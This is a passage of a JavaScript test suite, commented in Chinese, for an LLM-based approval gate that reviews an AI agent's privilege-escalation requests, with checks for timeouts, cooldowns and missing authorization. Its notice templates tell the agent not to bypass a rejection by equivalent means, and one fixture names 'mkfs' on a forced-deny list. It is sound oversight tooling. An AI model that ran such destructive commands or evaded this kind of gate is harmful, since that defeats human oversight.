  const baseReview = rt.review.bind(rt);
  rt.review = async (...args) => {
    const verdict = await baseReview(...args);
    reviewReturned = true;
    return verdict;
  };
  const outcome = await onApprovalRequest(request(controller.signal), next, rt);
  assert.equal(outcome, 'cancelled', '允许结算点复查读原信号：已中止 → cancelled（优先于允许返回）');
  const settle = state.settles[0];
  assert.equal(settle.outcome, 'cancelled');
  assert.equal(settle.source, 'signal');
  assert.equal(settle.settlementChecks.cancel.passed, false, '取消步记录原始信号的真实结论');
  assert.equal(state.injections.length, 0, '零允许通知（cancelled 不投递放行文案）');
  const decide = state.audits.find((row) => row.phase === 'decide');
  assert.equal(decide.decision, 'cancelled');
  assert.equal(decide.source, 'signal');
  assert.equal(state.nextCalls, 0, '未兑现允许不调 next');
});

test('允许结算点复查：结算后到达的中止信号不改写结果、不触发第二份通知（记录不可变）', async () => {
  // 装置：允许通知投递回调里中止原信号——结算记录已先行落盘（allowed-once），迟到的取消
  // 不改写结果、不触发第二份通知（design §4.4 L602）。
  const controller = new AbortController();
  const { rt, state, next } = makeRt(baseConfig(), {
    verdict: {
      decision: 'allow',
      authorizationBasis: { status: 'ok' },
      risk: 'low',
      authorization: 'high',
      reason: 'ok',
      toolCalls: 0,
      fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
    },
  });
  const baseInject = rt.inject.bind(rt);
  rt.inject = (agent, text) => {
    const returned = baseInject(agent, text);
    controller.abort(new Error('abort after settlement'));
    return returned;
  };
  const outcome = await onApprovalRequest(request(controller.signal), next, rt);
  assert.equal(outcome, 'allowed-once', '结算后到达的中止不改写结果');
  assert.equal(state.settles.length, 1, '恰一条结算记录（不可变、不追加）');
  assert.equal(state.settles[0].outcome, 'allowed-once');
  assert.equal(state.injections.length, 1, '不触发第二份通知');
  const decideRows = state.audits.filter((row) => row.phase === 'decide');
  assert.equal(decideRows.length, 1, '恰一行 decide');
});

test('允许结算点复查：复查时审批截止已过 → 按审查环节超时结算（排队口径折算、不重复计数）', async () => {
  // 装置：审查计时器回调永不触达（onReviewStart:'never'——竞速里没有到点形态），审查替身
  // 超过审查时限后返回 allow——步骤 5 的截止复查按 requestEntryAt+queueWait+timeoutMs 折算，
  // 已过截止＝审批期限耗尽，按 rejected/timeout、stage=review 结算；计数经任务体路径（本替身
  // 无任务体计数），gate 侧不重复计数。时限留足收尾界脱敏余量：装配守卫计时器武装到审查
  // 入口回调才清（onQueueEnter），过短会被升权理由脱敏的耗时抢先到点、误走装配超时路径。
  const cfg = baseConfig({ reviewer: { timeoutMs: 500 } });
  const { rt, state, next } = makeRt(cfg, {
    onReviewStart: 'never',
    reviewDelayMs: 800,
    verdict: {
      decision: 'allow',
      authorizationBasis: { status: 'ok' },
      risk: 'low',
      authorization: 'high',
      reason: 'ok',
      toolCalls: 0,
      fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '允许结算点复查发现截止已过 → 拒绝');
  const settle = state.settles[0];
  assert.equal(settle.outcome, 'rejected');
  assert.equal(settle.source, 'timeout');
  assert.equal(settle.stage, 'review', '环节记审查（不是装配）');
  const decide = state.audits.find((row) => row.phase === 'decide');
  assert.equal(decide.decision, 'rejected');
  assert.equal(decide.source, 'timeout');
  assert.equal(state.countTimeouts, 0, 'gate 侧不重复计数（计数经任务体路径）');
  assert.equal(state.nextCalls, 0, '未兑现允许不调 next');
});

// ── 授权上下文缺口分类（design §4.4）：只在可核对结论在场时渲染 ──

test('authInsufficiencyOf 直测：授权低/未知仅是触发条件，无结构化结论不产段；分类按载体成立', async () => {
  // 触发面：授权分级非 low/unknown（含显式撤销类拒绝的 high）→ 永不产段。
  assert.equal(authInsufficiencyOf({ fields: { auth: 'high' } }, undefined, {}), undefined, '授权充足不产段');
  assert.equal(authInsufficiencyOf({ fields: {} }, undefined, {}), undefined, '缺分级不产段');
  // 触发成立但无可核对结论（auth low／unknown 单独在场）→ 不产任何分类段（不从分数推导）。
  assert.equal(authInsufficiencyOf({ fields: { auth: 'low' } }, undefined, {}), undefined, 'auth=low 单独在场不推导缺口');
  assert.equal(authInsufficiencyOf({ fields: { auth: 'unknown' } }, {}, {}), undefined, 'auth=unknown 单独在场不推导缺口');
  // collection：采集状态可证不完整（读取失败＋可信省略范围＋审查侧到界标记逐项）。
  const withCollection = authInsufficiencyOf(
    {
      fields: { auth: 'low', degraded: 'budget-exhausted:scannedBytes' },
    },
    {
      readFailed: true,
      trusted: { omitted: { known: true, oldestSeq: 0, newestSeq: 2 }, rows: [] },
      degraded: [],
    },
    {},
  );
  assert.deepEqual(withCollection, {
    sections: [
      {
        key: 'collection',
        marks: [
          { key: 'readFailed' },
          { key: 'trustedOmitted', params: { oldest: 0, newest: 2 } },
          { key: 'budgetStopped', params: { item: 'scannedBytes' } },
        ],
      },
    ],
  }, '分类只在可核对结论在场时成立，明细为结构化 marks');
  // crossTurn：开关关闭＋较早轮次可信行（资格 history-only）两个事实齐备才成立。
  const withCrossTurn = authInsufficiencyOf(
    { fields: { auth: 'unknown' } },
    { trusted: { rows: [{ eligibility: 'history-only' }, { eligibility: 'current-turn' }] } },
    { authorization: { allowCrossTurn: false } },
  );
  assert.deepEqual(withCrossTurn, { sections: [{ key: 'crossTurn' }] });
  // 开关开启（或无 history-only 行）→ crossTurn 不成立。
  assert.equal(authInsufficiencyOf(
    { fields: { auth: 'unknown' } },
    { trusted: { rows: [{ eligibility: 'history-only' }] } },
    { authorization: { allowCrossTurn: true } },
  ), undefined, '开关开启＝旧允许有资格，缺口不成立');
  // fixedVersion：material-scope-incomplete 标记在场才成立。
  assert.deepEqual(
    authInsufficiencyOf({ fields: { auth: 'low', degraded: 'material-scope-incomplete' } }, {}, {}),
    { sections: [{ key: 'fixedVersion' }] },
  );
  // coverage：无结构化载体（判定面不产生「原文确实不含目标」结论）→ 永不成立（键已登记、不渲染）。
  assert.equal(authInsufficiencyOf({ fields: { auth: 'low' } }, { trusted: { rows: [{ eligibility: 'current-turn' }] } }, {}), undefined);
});

test('拒绝通知缺口段 zh 档逐键渲染：中文句身＋协议值原样（seq 范围／预算项名）', async () => {
  const zh = rejectText('risky', { risk: 'high', auth: 'low' }, 'zh', authInsufficiencyOf(
    { fields: { auth: 'low', degraded: 'budget-exhausted:scannedBytes' } },
    {
      readFailed: true,
      trusted: {
        omitted: { known: true, oldestSeq: 0, newestSeq: 2 },
        rows: [{ eligibility: 'history-only' }],
      },
      degraded: [],
    },
    { authorization: { allowCrossTurn: false } },
  ));
  assert.match(zh, /授权上下文缺口：采集不完整（转录读取失败; 可信条目省略（seq 0-2）; 取证预算到界（scannedBytes））。/u, 'collection 段中文句身、明细经字典渲染（明细间 ASCII 分号＋空格连接，seq 范围为协议值）');
  assert.ok(!zh.includes('transcript read failed'), 'zh 档不内嵌英文明细（明细经字典成词）');
  assert.match(zh, /授权上下文缺口：已采集到较早轮次的可信上下文/u, 'crossTurn 段中文渲染');
  const en = rejectText('risky', { risk: 'high', auth: 'low' }, 'en', authInsufficiencyOf(
    { fields: { auth: 'low' } },
    { readFailed: true },
    {},
  ));
  assert.match(en, /Authorization-context gap: collection was incomplete \(transcript read failed\)/u, 'en 档明细英文句');
});

// ── error 判定与拒绝分文案（requirements §4.3；三文案选择集中在结算分支） ────

test('审查流 error 判定 → 通道故障模板：点明非安全判定、可直接重试，不带绕过禁令', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    verdict: {
      decision: 'error',
      reason: 'attempt 2/2: empty payload',
      toolCalls: 0,
      fields: { degraded: 'output-empty', tools: 0, reason: 'attempt 2/2: empty payload' },
    },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '结算仍 fail-closed（本条只改注入语义）');
  const injected = state.injections[0];
  assert.match(injected, /通道故障/u);
  assert.match(injected, /可以直接重试/u);
  assert.match(injected, /重试会重新发起一次自动审查/u);
  assert.match(injected, /attempt 2\/2: empty payload/u, '审计 reason 原文进模板（尝试进度前缀随 reason 透传）');
  assert.match(injected, /不要连续反复重试/u, '防风暴指引必须在场，不得写成无限重试许可');
  assert.doesNotMatch(injected, /不要用等价手段绕过该拒绝/u, 'REJECTION_INSTRUCTIONS 只保留给 deny');
  // decide 行不因文案分选改变：source=llm、inject=yes、fail-closed 结算。
  const decide = state.audits.find((row) => row.phase === 'decide');
  assert.equal(decide.decision, 'rejected');
  assert.equal(decide.source, 'llm');
  assert.equal(decide.inject, 'yes');
});

test('deny 判定仍用拒绝模板（末句逐字回归）', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    verdict: { decision: 'deny', reason: 'risky', toolCalls: 0, fields: { risk: 'high', auth: 'low', tools: 0, degraded: 'none' } },
  });
  await onApprovalRequest(request(), next, rt);
  assert.match(state.injections[0], /本次升权请求被拒绝/u);
  assert.match(state.injections[0], /风险：high；授权证据：low/u);
  assert.equal(
    state.injections[0].endsWith('不要用等价手段绕过该拒绝；改用更安全的替代方案，或在告知风险后请用户明确批准；否则停止并请求用户输入。'),
    true,
    'deny 末句逐字不变',
  );
  assert.doesNotMatch(state.injections[0], /通道故障/u, 'deny 不冒充通道故障');
});

test('规则命中的直接拒绝走专用模板（含重送路径、无禁止绕过尾句）', async () => {
  // 需求 §4.3 通知分型：denyPatterns 规则直拒（source=rule）说明命中形态并告知合规重送路径，
  // 不带 REJECTION_INSTRUCTIONS 尾句——尾句只用于安全拒绝类。
  const { rt, state, next } = makeRt(baseConfig(), {
    pre: { action: 'deny', why: 'pattern', reason: '命令命中规则强制拒绝清单：键 "command" 命中模式 mkfs', fields: { mode: 'danger-full-access', tool: 'pwsh', source: 'rule' } },
  });
  await onApprovalRequest(request(), next, rt);
  const injected = state.injections[0];
  assert.match(injected, /被规则直接拒绝（未经模型审查/u);
  assert.match(injected, /命中规则：命令命中规则强制拒绝清单/u);
  assert.match(injected, /合规重送路径/u);
  assert.match(injected, /不算规避审查/u);
  assert.match(injected, /换等价写法达到同一危险结果的，仍按试图绕过审查处理/u, '边界句在场：等价写法仍按绕过处理');
  assert.doesNotMatch(injected, /不要用等价手段绕过该拒绝/u, '规则命中不使用禁止绕过尾句');
  assert.doesNotMatch(injected, /风险：/u, '规则命中无风险分级语义（未经模型审查）');
  assert.equal(state.settles[0].source, 'rule');
});

test('升权超上限直拒仍走安全拒绝模板（禁止绕过尾句在场）', async () => {
  // 无 source 的直拒（升权超上限、无证据直拒）不属「规则命中」，保留安全拒绝模板与末句。
  const { rt, state, next } = makeRt(baseConfig(), {
    pre: { action: 'deny', why: 'ceiling', reason: '升权目标 universe 超过自动放行上限 danger-full-access', fields: { mode: 'universe', tool: 'pwsh' } },
  });
  await onApprovalRequest(request(), next, rt);
  assert.match(state.injections[0], /本次升权请求被拒绝/u);
  assert.match(state.injections[0], /不要用等价手段绕过该拒绝/u, '升权超上限属安全拒绝类，尾句保留');
  assert.doesNotMatch(state.injections[0], /合规重送路径/u);
});

test('超时文案回归：timedOut 判定不受三文案分选影响', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    verdict: { decision: 'error', reason: 'review timeout', toolCalls: 0, timedOut: true, fields: {} },
  });
  await onApprovalRequest(request(), next, rt);
  assert.match(state.injections[0], /自动审批未在时限内完成（超时）/u);
  assert.match(state.injections[0], /超时环节：审查超时/u);
  assert.doesNotMatch(state.injections[0], /通道故障/u);
  assert.doesNotMatch(state.injections[0], /不要用等价手段绕过该拒绝/u);
});

test('breaker-open 走通道故障分类的专用处置：等待冷却或报告用户，不建议冷却期直接重试', async () => {
  // 处置专用化（需求 §4.3：冷却期间应等待或报告，不能反复立即重试）：仍按通道故障分类
  // （非危险／非超时、无绕过禁令），但 breaker-open 不复用「同一操作可以直接重试」的通用
  // 指引——冷却中的重试不会发起审查；reason 随行携带冷却语义与等待要求。两语成对断言。
  const zh = makeRt(baseConfig(), {
    verdict: {
      decision: 'error',
      reason: '审查未执行：breaker-open（冷却中，拒绝密集或故障密集；请等待冷却结束或报告用户，立即重试不会发起审查）',
      toolCalls: 0,
      fields: { degraded: 'breaker-open', tools: 0, reason: '审查未执行：breaker-open（冷却中，拒绝密集或故障密集；请等待冷却结束或报告用户，立即重试不会发起审查）' },
    },
  });
  await onApprovalRequest(request(), zh.next, zh.rt);
  assert.match(zh.state.injections[0], /通道故障/u, '仍按通道故障分类');
  assert.match(zh.state.injections[0], /冷却期内重试不会发起新的自动审查/u, '点明冷却期重试无效');
  assert.match(zh.state.injections[0], /等待冷却结束后再重试/u, '处置是等待或报告');
  assert.doesNotMatch(zh.state.injections[0], /同一操作可以直接重试/u, '不建议冷却期直接重试');
  assert.match(zh.state.injections[0], /这不是「判定为危险」/u, '非危险口径保持');
  assert.doesNotMatch(zh.state.injections[0], /不要用等价手段绕过该拒绝/u);
  const en = makeRt(baseConfig({ language: { agent: 'en' } }), {
    verdict: {
      decision: 'error',
      reason: 'review not run: breaker-open (cooldown active after a dense run of denials or failures; wait until the cooldown ends or report to the user - an immediate retry will not start a review)',
      toolCalls: 0,
      fields: { degraded: 'breaker-open', tools: 0 },
    },
  });
  await onApprovalRequest(request(), en.next, en.rt);
  assert.match(en.state.injections[0], /Automatic approval channel failure/u, 'en 档同族模板');
  assert.match(en.state.injections[0], /a retry during the cooldown will not start a new review/u);
  assert.match(en.state.injections[0], /Wait until the cooldown ends before retrying/u);
  assert.doesNotMatch(en.state.injections[0], /You may retry the same operation directly/u, 'en 档同样不建议冷却期直接重试');
  assert.doesNotMatch(en.state.injections[0], /do not use equivalent means to bypass/u);
});

test('external-condition-unverified 走专用处置：终检否决 allow 不冒称通道故障、不指引原样重试，两语成对', async () => {
  // 指定再核未通过（design §4.5 步骤 4 允许出口终检否决）：gate 把 allow 收紧为 error＋
  // degraded=external-condition-unverified。通知分选不得落通道故障模板——其「可直接重试」
  // 会引导无效重试（核验结果不因重试改变）；专用模板保持非危险口径、指引先恢复外部对象
  // 与授权登记再重新送审。否决由 gate 终检现场执行（输入是 allow 判定＋失败的再核结果）。
  const vetoVerdict = () => ({
    decision: 'allow',
    reason: 'checked',
    toolCalls: 1,
    fields: { risk: 'low', auth: 'high', tools: 1, degraded: 'none' },
    // status=ok 先过依据终检（must-verify 动作的允许出口防御检查），让指定再核终检单独触发。
    authorizationBasis: { status: 'ok', refs: [{ token: 't1', designated: { path: 'D:/w/spec.md' } }] },
    designatedRecheck: { allPassed: false, perToken: [{ token: 't1', passed: false, reason: 'recheck-failed' }] },
  });
  const zh = makeRt(baseConfig(), { verdict: vetoVerdict() });
  await onApprovalRequest(request(), zh.next, zh.rt);
  assert.equal(zh.state.injections.length, 1, '拒绝照常注入');
  assert.match(zh.state.injections[0], /审查结论为允许，但必要外部条件未核验，允许未兑现/u, '专用模板开口');
  assert.match(zh.state.injections[0], /允许未兑现：必要外部条件未核验（指定再核失败：t1:recheck-failed）/u, '否决理由随行');
  assert.match(zh.state.injections[0], /不是「判定为危险」，也不是通道故障/u, '非危险口径且不冒称通道故障');
  assert.match(zh.state.injections[0], /核验结果不因重试而改变，请勿原样重试同一动作/u, '不指引原样重试');
  assert.match(zh.state.injections[0], /恢复外部对象与授权登记/u, '处置是恢复后重新送审');
  assert.doesNotMatch(zh.state.injections[0], /自动审批通道故障/u, '不落通道故障模板');
  assert.doesNotMatch(zh.state.injections[0], /同一操作可以直接重试/u, '不出现可重试指引');
  assert.doesNotMatch(zh.state.injections[0], /不要用等价手段绕过该拒绝/u, '不落安全拒绝类尾句');
  assert.equal(zh.state.settles[0].designatedRecheck.allPassed, false, '结算记录携带再核结果');
  assert.equal(zh.state.settles[0].source, 'llm', '结算来源不因通知分选改变');

  const en = makeRt(baseConfig({ language: { agent: 'en' } }), { verdict: vetoVerdict() });
  await onApprovalRequest(request(), en.next, en.rt);
  assert.match(en.state.injections[0], /The review returned allow, but required external conditions were unverified/u);
  assert.match(en.state.injections[0], /not a "judged dangerous" outcome and not a channel failure/u);
  assert.match(en.state.injections[0], /do not retry the same action unchanged/u);
  assert.match(en.state.injections[0], /verify and restore the external objects and the authorization registration/u);
  assert.doesNotMatch(en.state.injections[0], /Automatic approval channel failure/u, 'en 档不落通道故障模板');
  assert.doesNotMatch(en.state.injections[0], /You may retry the same operation directly/u);
});

test('内部异常 catch 分支注入同样走通道故障模板（gate.internalError 拼 {reason} 位）', async () => {
  // configFor 抛错直接进 catch 逃逸分支（不经过 review 包装的 error verdict 路径）。
  const { rt, state, next } = makeRt(baseConfig());
  rt.configFor = async () => {
    throw new Error('cfg exploded');
  };
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected');
  const injected = state.injections[0];
  assert.match(injected, /通道故障/u);
  assert.match(injected, /审查器内部错误：.*cfg exploded/u, 'gate.internalError 键拼进 {reason} 位');
  assert.match(injected, /可以直接重试/u);
  assert.doesNotMatch(injected, /不要用等价手段绕过该拒绝/u);
  const errorLine = state.audits.find((row) => row.phase === 'error');
  assert.equal(errorLine.decision, 'rejected');
  assert.equal(errorLine.source, 'error');
});

// ── error 计入冷却（gate 接线层；requirements §4.4／design §5.3） ────────────

test('连续 error 冷却打开：下一请求零 LLM 调用、注入通道故障模板（真调度器接线）', async () => {
  const { rt, state, next } = makeRt(baseConfig());
  // 与 lib/index.js 的 rt.review 同形接线：scheduler.run 包审查任务、record 在任务体内结算
  // （dedupe 同 key 单次计数）、superseded 跳过、失败映射 error verdict（design §5.3）。
  const scheduler = createScheduler({ max: 2 });
  let llmCalls = 0;
  rt.review = async (req, located, pre, cfg, opts) => {
    const result = await scheduler.run({ sessionId: 's1', callId: req?.callId }, async () => {
      llmCalls += 1;
      const value = {
        decision: 'error',
        reason: 'attempt 2/2: empty payload',
        toolCalls: 0,
        fields: { degraded: 'output-empty', tools: 0, reason: 'attempt 2/2: empty payload' },
      };
      if (value.superseded !== true) scheduler.record(value.decision);
      return value;
    });
    if (result.ok !== true) {
      const reason = result.reason === 'breaker-open'
        ? '审查未执行：breaker-open（冷却中，拒绝密集或故障密集）'
        : `审查未执行：${result.reason}`;
      const fields = { degraded: result.reason, tools: 0, reason };
      return { decision: 'error', reason, toolCalls: 0, fields };
    }
    return result.value;
  };
  // 前三个请求（不同 callId）：error 判定经 record 计数，第三次打开冷却（consecutiveDenials=3 缺省）。
  for (let index = 1; index <= 3; index += 1) {
    const outcome = await onApprovalRequest({ ...request(), callId: `c${index}` }, next, rt);
    assert.equal(outcome, 'rejected');
  }
  assert.equal(llmCalls, 3);
  assert.equal(scheduler.state().breakerOpen, true, 'error 与 deny 同权：三次连发打开冷却');
  // 第四个请求：零 LLM 调用（计数不增），注入通道故障模板并写明 breaker-open。
  const outcome = await onApprovalRequest({ ...request(), callId: 'c4' }, next, rt);
  assert.equal(outcome, 'rejected');
  assert.equal(llmCalls, 3, '冷却打开后不得再发起 LLM 调用');
  const injected = state.injections[3];
  assert.match(injected, /通道故障/u);
  assert.match(injected, /breaker-open（冷却中，拒绝密集或故障密集）/u);
  assert.doesNotMatch(injected, /不要用等价手段绕过该拒绝/u);
  const decide = state.audits.filter((row) => row.phase === 'decide').at(-1);
  assert.equal(decide.inject, 'yes');
});

// ── §8.4 结算记录：每审批恰一条、全路径覆盖 ─────────────────────────────────

/** 断言结算行公共骨架：kind/approvalId/起止/身份背景字段。 */
function assertSettleShape(settle, state, { outcome, source }) {
  assert.equal(settle.kind, 'settle');
  assert.equal(settle.approvalId, state.id, '审批实例 id＝应答者入口生成的请求 id');
  assert.equal(settle.sessionId, 's1');
  assert.equal(settle.callId, 'call_1');
  assert.equal(settle.toolName, 'pwsh');
  assert.equal(settle.outcome, outcome);
  assert.equal(settle.source, source);
  assert.equal(Number.isFinite(settle.startedAt), true);
  assert.equal(Number.isFinite(settle.endedAt), true);
}

test('结算记录：allow → allowed-once/llm，queueMs 与身份背景字段在场', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { preset: 'auto-approve' });
  rt.review = async () => ({
    decision: 'allow',
    authorizationBasis: { status: 'ok' },
    reason: 'ok',
    toolCalls: 0,
    queueMs: 7,
    fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once');
  assert.equal(state.settles.length, 1);
  const settle = state.settles[0];
  assertSettleShape(settle, state, { outcome: 'allowed-once', source: 'llm' });
  assert.equal(settle.queueMs, 7, '排队观测随判定返回并进结算');
  assert.equal(settle.origin, 'main');
  assert.equal(settle.escalation, 'danger-full-access', '升权目标取 screen 的 fields.mode');
  assert.equal(settle.preset, 'auto-approve');
  assert.match(settle.reason, /ok/);
  assert.match(settle.subject, /npm i/, '无审查记录路径也带 subject 摘要');
  assert.equal(settle.humanWaitMs, undefined, '未交人工：humanWaitMs 缺失（§8.5）');
  assert.equal(settle.stage, undefined, '非调度失败不写 stage');
  // 允许依据证明随结算记录落盘（design §3.2.4）：ok 状态原样携带。
  assert.equal(settle.authorizationBasis?.status, 'ok');
});

test('允许出口防御性终检（design §3.2.2/§3.2.4）：必须核对动作缺依据证明 → 不兑现 allow，fail-closed', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { preset: 'auto-approve' });
  // 必须核对动作（默认请求 pwsh＋回查 npm i 命中实质命令模式）＋无 authorizationBasis 的 allow。
  rt.review = async () => ({
    decision: 'allow',
    reason: 'ok',
    toolCalls: 0,
    fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '缺依据的 allow 不兑现，按 fallback 拒绝');
  const decide = state.audits.find((line) => line.phase === 'decide');
  assert.equal(decide.decision, 'rejected');
  assert.match(decide.degraded, /authorization-basis-missing/u, '审计行标注缺依据降级');
  assert.match(String(state.settles[0].reason), /缺少可采纳的授权依据/u, '结算记录写明不兑现原因');
});

test('允许出口防御性终检：必须核对动作携合规 risk-rule 证明（准入合同）→ 照常兑现 allow', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { preset: 'auto-approve' });
  // 必须核对动作（回查 npm i 实质命令模式）＋准入合同成立的 risk-rule 证明
  //（§4.6：四条件由审查链核对，gate 终检只看 status!=='ok'）——不因基据类型改判。
  rt.review = async () => ({
    decision: 'allow',
    authorizationBasis: { status: 'ok', basis: 'risk-rule', registeredBy: 'model', refs: [], policyCategories: [] },
    reason: 'ok',
    toolCalls: 0,
    fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once', '合规 risk-rule 证明经终检兑现');
  assert.equal(state.settles[0].authorizationBasis?.basis, 'risk-rule');
  const decide = state.audits.find((line) => line.phase === 'decide');
  assert.equal(decide.decision, 'allowed-once');
});

test('允许出口防御性终检：例行只读动作不要求依据证明（程序登记路径），allow 照常兑现', async () => {
  const { rt, state, next } = makeRt(baseConfig(), {
    preset: 'auto-approve',
    located: { command: undefined, cwd: 'C:/work', degraded: [] },
  });
  rt.review = async () => ({
    decision: 'allow',
    reason: 'ok',
    toolCalls: 0,
    fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
  });
  // 只读白名单工具名（无命令体）→ floor=routine-read：无 authorizationBasis 的 allow 仍兑现。
  const readonlyRequest = { ...request(), toolName: 'read' };
  const outcome = await onApprovalRequest(readonlyRequest, next, rt);
  assert.equal(outcome, 'allowed-once');
  assert.equal(state.settles.length, 1);
});

// ── 允许出口终检之 designated 结算再核（design §4.5 步骤 4／§3.4 指定版本绑定）──
// 依据证明携带 designated 引用时，审查器在任务体内执行的逐 token 再核结果
// （designatedRecheck）必须在场且全部通过；否则 allow 不兑现（结构防线：移除审查侧
// 执行或本检查点任一，装置即红）。

test('允许出口终检 designated 再核：全部通过 → allow 兑现，结算记录带 designatedRecheck（§8.2 接口形状）', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { preset: 'auto-approve' });
  rt.review = async () => ({
    decision: 'allow',
    authorizationBasis: { status: 'ok', basis: 'trusted-original', refs: [{ seq: 3, designated: { parentRef: 'hr_1', localRef: 'lref_a' } }] },
    designatedRecheck: { allPassed: true, perToken: [{ token: 'lref_a', passed: true, reason: 'ok' }] },
    reason: 'ok',
    toolCalls: 0,
    fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'allowed-once', '再核全部通过的 designated allow 照常兑现');
  assert.deepEqual(
    state.settles[0].designatedRecheck,
    { allPassed: true, perToken: [{ token: 'lref_a', passed: true, reason: 'ok' }] },
    '再核结果原样落结算记录（摘要投影消费同形）',
  );
});

test('允许出口终检 designated 再核：失败 → 不兑现 allow，按 external-condition-unverified 降级拒绝', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { preset: 'auto-approve' });
  rt.review = async () => ({
    decision: 'allow',
    authorizationBasis: { status: 'ok', basis: 'trusted-original', refs: [{ seq: 3, designated: { parentRef: 'hr_1', localRef: 'lref_a' } }] },
    designatedRecheck: { allPassed: false, perToken: [{ token: 'lref_a', passed: false, reason: 'generation-changed' }] },
    reason: 'ok',
    toolCalls: 0,
    fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '指定对象已改写的 allow 不兑现，按 fallback 拒绝');
  const decide = state.audits.find((line) => line.phase === 'decide');
  assert.equal(decide.decision, 'rejected');
  assert.match(decide.degraded, /external-condition-unverified/u, '审计行标注外部条件未核验降级');
  assert.match(String(state.settles[0].reason), /必要外部条件未核验/u, '结算记录写明不兑现原因');
  assert.match(String(state.settles[0].reason), /lref_a:generation-changed/u, '失败 token 与稳定失败码可复盘');
  assert.deepEqual(
    state.settles[0].designatedRecheck,
    { allPassed: false, perToken: [{ token: 'lref_a', passed: false, reason: 'generation-changed' }] },
    '降级路径的结算记录同样透出再核结果',
  );
});

test('允许出口终检 designated 再核：结果缺失（审查侧未执行的结构性负例）→ 同样不兑现', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { preset: 'auto-approve' });
  // 携带 designated 引用但无 designatedRecheck 字段：替身／旁路形态不得绕过结算再核。
  rt.review = async () => ({
    decision: 'allow',
    authorizationBasis: { status: 'ok', basis: 'trusted-original', refs: [{ seq: 3, designated: { parentRef: 'hr_1', localRef: 'lref_a' } }] },
    reason: 'ok',
    toolCalls: 0,
    fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
  });
  const outcome = await onApprovalRequest(request(), next, rt);
  assert.equal(outcome, 'rejected', '再核结果缺失＝未核验，不冒充通过');
  const decide = state.audits.find((line) => line.phase === 'decide');
  assert.match(decide.degraded, /external-condition-unverified/u);
  assert.match(String(state.settles[0].reason), /结算再核结果缺失/u, '如实验证缺口来源');
});

// 允许出口两道防御终检的 reason 随 language.agent 两语（design §7.5「协议层不硬编码
// 单一语言」）：en 档与 zh 档各自成句——与 budgetVeto 终检同纪律，替身／旁路触发面
// 不产生混语通知。
test('允许出口防御终检理由随 language.agent 两语（§7.5）：en 档 basisVeto 与 designatedVeto（含结果缺失回退说明）', async () => {
  const enCfg = baseConfig({ language: { agent: 'en' } });
  // basisVeto：必须核对动作缺可采纳依据——en 渲染含缺省稳定码。
  {
    const { rt, state, next } = makeRt(enCfg, { preset: 'auto-approve' });
    rt.review = async () => ({
      decision: 'allow',
      reason: 'ok',
      toolCalls: 0,
      fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
    });
    const outcome = await onApprovalRequest(request(), next, rt);
    assert.equal(outcome, 'rejected');
    assert.match(
      String(state.settles[0].reason),
      /allow not honored: the must-verify action lacks an admissible authorization basis \(authorization-basis-missing\)/u,
      'en 档依据缺失否决整句成词（缺省稳定码占位）',
    );
  }
  // designatedVeto 逐 token 失败：en 明细分隔符为逗号＋空格。
  {
    const { rt, state, next } = makeRt(enCfg, { preset: 'auto-approve' });
    rt.review = async () => ({
      decision: 'allow',
      authorizationBasis: { status: 'ok', basis: 'trusted-original', refs: [{ seq: 3, designated: { parentRef: 'hr_1', localRef: 'lref_a' } }, { seq: 4, designated: { parentRef: 'hr_2', localRef: 'lref_b' } }] },
      designatedRecheck: { allPassed: false, perToken: [{ token: 'lref_a', passed: false, reason: 'generation-changed' }, { token: 'lref_b', passed: false, reason: 'registration-lost' }] },
      reason: 'ok',
      toolCalls: 0,
      fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
    });
    await onApprovalRequest(request(), next, rt);
    assert.match(
      String(state.settles[0].reason),
      /allow not honored: required external conditions unverified \(designated recheck failed: lref_a:generation-changed, lref_b:registration-lost\)/u,
      'en 档指定再核否决整句成词（逗号分隔明细）',
    );
  }
  // designatedVeto 结果缺失的回退说明：en 回退语与 zh「结算再核结果缺失」同义成键。
  {
    const { rt, state, next } = makeRt(enCfg, { preset: 'auto-approve' });
    rt.review = async () => ({
      decision: 'allow',
      authorizationBasis: { status: 'ok', basis: 'trusted-original', refs: [{ seq: 3, designated: { parentRef: 'hr_1', localRef: 'lref_a' } }] },
      reason: 'ok',
      toolCalls: 0,
      fields: { risk: 'low', auth: 'high', tools: 0, degraded: 'none' },
    });
    await onApprovalRequest(request(), next, rt);
    assert.match(
      String(state.settles[0].reason),
      /allow not honored: required external conditions unverified \(designated recheck failed: designated recheck result missing\)/u,
      'en 档结果缺失走回退说明键（不残留单一语言硬编码）',
    );
  }
});

test('允许出口终检 designated 再核：无 designated 引用的 allow 不进本检查（例行照常兑现）', async () => {
  const { rt, state, next } = makeRt(baseConfig(), { preset: 'auto-approve' });
  rt.review = async () => ({
    decision: 'allow',
